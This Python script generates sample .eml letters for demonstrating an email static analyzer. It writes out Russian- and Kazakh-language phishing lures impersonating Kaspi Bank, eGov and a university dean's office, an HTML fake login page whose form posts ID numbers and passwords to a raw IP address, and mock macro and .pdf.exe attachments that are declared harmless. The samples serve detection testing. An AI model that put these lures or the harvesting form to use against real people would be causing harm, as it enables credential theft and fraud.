"""Generate the demo .eml letters in this folder.

    python samples/emails/make_samples.py

All "malicious" attachments are harmless fakes: they only LOOK like attacks
(right magic bytes, macro project name, encrypted-archive flag) so the
static analyzer can be demonstrated without real malware.
"""
import io
import os
import zipfile
from email.message import EmailMessage
from email.utils import format_datetime
from datetime import datetime, timedelta, timezone

OUT = os.path.dirname(os.path.abspath(__file__))
NOW = datetime(2026, 12, 1, 9, 30, tzinfo=timezone(timedelta(hours=5)))


def base(subject, from_, to="student@aues.kz", auth=None, reply_to=None, return_path=None, minutes=0):
    msg = EmailMessage()
    msg["Subject"] = subject
    msg["From"] = from_
    msg["To"] = to
    msg["Date"] = format_datetime(NOW + timedelta(minutes=minutes))
    msg["Message-ID"] = f"<{abs(hash(subject)) % 10**12}@phantom.sample>"
    if reply_to:
        msg["Reply-To"] = reply_to
    if return_path:
        msg["Return-Path"] = return_path
    if auth:
        msg["Authentication-Results"] = f"mx.aues.kz; {auth}"
    return msg


def save(name, msg):
    with open(os.path.join(OUT, name), "wb") as fh:
        fh.write(msg.as_bytes())
    print("wrote", name)


def fake_docm() -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("word/document.xml", "<w:document><w:body><w:p><w:r><w:t>Включите содержимое, чтобы увидеть счёт</w:t></w:r></w:p></w:body></w:document>")
        z.writestr("word/vbaProject.bin", b"PHANTOM HARMLESS TEST: imitation of a VBA project, contains no code")
    return buf.getvalue()


def fake_exe() -> bytes:
    return b"MZ" + b"\x00" * 58 + b"PHANTOM HARMLESS TEST FILE - not a real program" + b"\x00" * 64


def encrypted_zip() -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as z:
        for name in ("Список_студентов.pdf.lnk", "Приказ_о_стипендии.docm"):
            info = zipfile.ZipInfo(name, date_time=(2026, 11, 30, 18, 0, 0))
            z.writestr(info, b"PHANTOM HARMLESS TEST")
    # zipfile cannot encrypt, so we only set the "encrypted" flag bit in the
    # local and central headers: the archive LOOKS password-protected.
    data = bytearray(buf.getvalue())
    for sig, offset in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        pos = data.find(sig)
        while pos != -1:
            data[pos + offset] |= 0x1
            pos = data.find(sig, pos + 4)
    return bytes(data)


def main():
    # 1. legitimate Kaspi notification
    m = base("Ваш заказ доставлен", "Kaspi.kz <noreply@kaspi.kz>",
             auth="spf=pass smtp.mailfrom=kaspi.kz; dkim=pass header.d=kaspi.kz; dmarc=pass header.from=kaspi.kz")
    m.set_content("Здравствуйте! Ваш заказ №4815162342 доставлен в постамат. Подробнее в приложении Kaspi.kz.")
    m.add_alternative('<p>Здравствуйте! Ваш заказ №4815162342 доставлен в постамат.</p>'
                      '<p><a href="https://kaspi.kz/shop/orders">Мои заказы</a></p>', subtype="html")
    save("01_legit_kaspi.eml", m)

    # 2. classic credential phishing with a disguised link
    m = base("Срочно: подтвердите данные, иначе счёт будет заблокирован",
             "Kaspi Bank <security@kaspi-support.top>",
             auth="spf=pass smtp.mailfrom=kaspi-support.top; dkim=none; dmarc=none",
             reply_to="kaspi.help.kz@gmail.com", return_path="bounce@mailer-x7.ru", minutes=5)
    m.set_content("Уважаемый клиент! Мы зафиксировали подозрительный вход. Ваш счёт будет заблокирован "
                  "в течение 24 часов. Подтвердите свои данные: https://kaspi.kz/login")
    m.add_alternative(
        '<p>Уважаемый клиент!</p><p>Мы зафиксировали подозрительный вход в ваш аккаунт. '
        'Ваш счёт будет <b>заблокирован в течение 24 часов</b>.</p>'
        '<p>Чтобы сохранить доступ, подтвердите свои данные: '
        '<a href="https://kaspi.kz.secure-verify.top/login?session=8f3a1c">https://kaspi.kz/login</a></p>'
        '<p>Служба безопасности Kaspi Bank</p>', subtype="html")
    save("02_phish_kaspi_link.eml", m)

    # 3. eGov fine with an HTML attachment that is a fake login page
    m = base("Неоплаченный штраф ПДД — оплатите до конца дня", "eGov.kz <notify@egov-kz.online>",
             auth="spf=fail smtp.mailfrom=egov-kz.online; dkim=fail; dmarc=fail header.from=egov-kz.online", minutes=10)
    m.set_content("На вас выписан штраф. Откройте вложение, чтобы посмотреть постановление и оплатить штраф "
                  "сегодня до 23:59, иначе сумма удвоится.")
    page = ('<!doctype html><html><head><title>eGov.kz — вход</title></head><body>'
            '<h2>Электронное правительство eGov.kz</h2><p>Войдите, чтобы увидеть постановление</p>'
            '<form action="http://45.61.2.7/collect.php" method="post">'
            '<input name="iin" placeholder="ИИН"><input type="password" name="pass" placeholder="Пароль">'
            '<button>Войти</button></form>'
            '<script>var d=atob("UEhBTlRPTSBIQVJNTEVTUyBURVNU");</script></body></html>')
    m.add_attachment(page.encode("utf-8"), maintype="text", subtype="html", filename="Штраф_eGov_2026.html")
    save("03_phish_egov_html_attachment.eml", m)

    # 4. invoice with a macro document and a double-extension "pdf.exe"
    m = base("Счёт на оплату №1127 и акт сверки", "Бухгалтерия <buh@company-docs.xyz>",
             to="accountant@aues.kz", auth="spf=softfail smtp.mailfrom=company-docs.xyz; dkim=none; dmarc=none", minutes=15)
    m.set_content("Добрый день! Во вложении счёт на оплату и акт сверки. Если документ не отображается, "
                  "нажмите «Включить содержимое». Оплатить нужно срочно, сегодня.")
    m.add_attachment(fake_docm(), maintype="application", subtype="vnd.ms-word.document.macroEnabled.12",
                     filename="Счет_на_оплату_1127.docm")
    m.add_attachment(fake_exe(), maintype="application", subtype="pdf", filename="Акт_сверки.pdf.exe")
    save("04_invoice_macro_and_exe.eml", m)

    # 5. password-protected archive, password in the letter
    m = base("Документы по социальной стипендии", "Деканат <dekanat.aues@mail.ru>",
             auth="spf=pass smtp.mailfrom=mail.ru; dkim=pass header.d=mail.ru; dmarc=pass header.from=mail.ru", minutes=20)
    m.set_content("Здравствуйте! Для получения социальной стипендии ознакомьтесь со списком во вложении. "
                  "Пароль от архива: 2026. Срок — до завтра.")
    m.add_attachment(encrypted_zip(), maintype="application", subtype="zip", filename="Стипендия_документы.zip")
    save("05_password_archive.eml", m)

    # 6. Kazakh "bank security" scam without any links
    m = base("Шотыңыз бұғатталды / Ваш счёт заблокирован",
             "Kaspi Қауіпсіздік қызметі <kaspi.qauipsizdik@mail.ru>",
             auth="spf=pass smtp.mailfrom=mail.ru; dkim=pass header.d=mail.ru; dmarc=pass header.from=mail.ru", minutes=25)
    m.set_content("Құрметті клиент! Сіздің Kaspi шотыңыз бұғатталды: күдікті операция анықталды. "
                  "Дереу қауіпсіздік қызметіне хабарласыңыз +7 747 111 22 33 және SMS кодты айтыңыз.\n\n"
                  "Уважаемый клиент! По вашей карте зафиксирована мошенническая операция. Срочно позвоните "
                  "по номеру +7 747 111 22 33 и назовите код из SMS, чтобы отменить перевод.")
    save("06_call_center_scam_kk_ru.eml", m)

    # 7. legitimate university letter
    m = base("Расписание экзаменов на зимнюю сессию", "АУЭС <info@aues.kz>",
             auth="spf=pass smtp.mailfrom=aues.kz; dkim=pass header.d=aues.kz; dmarc=pass header.from=aues.kz", minutes=30)
    m.set_content("Уважаемые студенты! Расписание экзаменов опубликовано на сайте: https://aues.kz/students/schedule")
    save("07_legit_university.eml", m)

    # 8. borderline marketing letter: unknown shop, short link, "bonus" — should be SUSPICIOUS, not quarantined
    m = base("Ваш персональный бонус 5 000 ₸ сгорит в пятницу", "ShopKZ <news@shopkz-market.store>",
             auth="spf=pass smtp.mailfrom=shopkz-market.store; dkim=pass header.d=shopkz-market.store; dmarc=none", minutes=35)
    m.set_content("Здравствуйте! На вашем счёте 5 000 бонусов. Успейте потратить их до пятницы: "
                  "https://bit.ly/shopkz-bonus\nОтписаться от рассылки можно в профиле.")
    save("08_suspicious_promo.eml", m)


if __name__ == "__main__":
    main()
